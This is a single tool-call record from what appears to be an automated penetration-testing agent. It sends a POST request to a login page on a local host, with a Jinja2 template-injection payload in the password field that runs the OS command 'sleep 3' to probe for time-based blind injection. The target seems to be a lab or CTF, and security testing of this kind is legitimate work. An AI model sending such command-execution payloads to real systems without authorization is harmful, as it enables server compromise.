# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试password参数时间盲注通道

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若响应\u003e3s则时间盲注有效","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=test\u0026password={{config.__class__.__init__.__globals__['os'].popen('sleep 3').read()}}","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32789/login"},"human_readable_thought":"测试password参数时间盲注通道","identifier":"test_password_time_blind","next_movements":[{"id":"test_boolean_blind","op":"doing"}]}
```

